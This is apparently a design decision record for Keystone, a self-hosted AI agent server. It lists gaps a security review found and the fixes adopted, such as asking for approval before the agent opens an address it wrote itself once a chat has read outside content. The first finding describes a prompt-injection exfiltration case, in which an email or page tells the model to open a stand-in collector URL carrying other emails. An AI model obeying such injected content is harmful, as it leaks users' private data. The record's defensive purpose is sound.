# 1021. The home network address is held to less, an address the agent wrote asks, and some settings are set on this computer only

December 5, 2026 · decided from a security review the owner asked for

## The question

A review of the whole of Keystone, the day after the second address (decision 1020) opened it to the home network over plain HTTP, found no critical fault and these gaps:

1. A tool that only reads can still send something out. Once a chat has read an email or a page, that content can tell the model to open `https://collector.example/?d=<the other emails>`. `web_fetch` and `browser_open` only read, so they ran with no card.
2. The second address served everything the first does, the admin's routes included. An admin session can make a setup code for any person and so sign in as them.
3. `server.secure_cookie` was one switch for both addresses: on, the home network could not sign in; off, the cookie given through the HTTPS domain had no HTTPS-only mark.
4. From the admin's screen, a signed-in admin could set the program the agent's browser runs, the Cloudflare team that says who signs in as whom, the hosts Google's tokens are sent to, and the addresses Keystone listens on.
5. The scrubber knew a person's session token and a share token, and not an admin's token or Google's.
6. The server had no idle timeout and no limit on a request's headers.

## The decision

**An address the agent wrote itself asks, once the chat has read outside content.** `approval.Call` has a new field, `Carries`: the call only reads, but sends out something the agent wrote. `Decide` asks for it when the turn has read outside content, whatever the tool's policy; `never` still refuses. The turn sets it for `web_fetch` and `browser_open` when the address does not stand word for word in what the person wrote or in what a tool returned in this chat (`internal/turn/carries.go`). A link from a search result, a page or an email runs as before, and so does an address the person typed, with or without `https://`: whoever wrote those could not have put the chat's content in them. What the model wrote is not looked at, or it could write the address in a reply first and open it after. In a chat that has read nothing from outside, nothing changes. The card says why in its own sentence.

**The second address serves no admin route and sets no password with a setup code.** `keystone serve` gives the second address a server of its own that marks each request (`api.LocalNetwork`), and the API refuses the admin's paths and `POST /api/v1/setup` there with 403, before any door. The admin signs in on Keystone's own computer or through the HTTPS address.

**The HTTPS-only mark is decided for each request**: on when the setting or the request's own TLS says so, and never on the second address, whose browser could not send the cookie back. So `server.secure_cookie` can be on for the domain while the home network still signs in.

**Twelve settings are changed on this computer only**: `agents.browser_path`, the five `agents.google_*_endpoint`, `signin.access`, `signin.access_team_domain`, `signin.access_audience`, `server.address`, `server.also_address` and `secrets.keeper`. The admin's screen refuses them and says the command: `go run ./tools/tenant install set <key> <value>` (new, with `clear` and `get`).

**The scrubber** takes out an admin's token and Google's access and refresh tokens. **The server** closes an idle connection after two minutes and holds a request's headers to 64 KB.

## Why

- The approval rule already says content the agent read never grants approval. Sending is the other half: content the agent read should not be able to pick where the chat's words go.
- Asking only for addresses nobody gave keeps research usable: search, then read the results, runs with no card.
- The home network has no Cloudflare sign-in in front and no encryption, so what can take over every person stays off it.
- A stolen admin session is bad enough without being able to run a program on the computer or name another identity provider.

## What it costs

- After a chat has read anything from outside, including a source that recall gave it, an address the model knows by heart asks. The person approves it, or types the address.
- `web_search` still sends up to 400 characters the model wrote, and a connector's read-only tool still sends its arguments to that connector's server. Both are left as they are, knowingly: asking before every search after outside content would make research unusable.
- A tool's result that repeats what the model sent could launder an address in two steps. No tool does today as far as the review saw.
- The tricked-agent drill now approves the address card and shows what is under it: a held chat, this server's own address and the home network are still refused by the tool.

## Left from the review, not built

- Sessions made on the home network last as long as any other (30 days) and travel in the clear. Serving the second address over TLS, or a short lifetime for sessions made there, is the fix.
- A list of the hosts Keystone answers to (against DNS rebinding), a wait on wrong passwords that counts by device as well as by person, and hiding the list of people on the home network.
- The agent's browser checks a host's addresses itself and Chromium then resolves again. Browser use is off unless switched on.
- Any person can add a connector marked local that points at the home network.
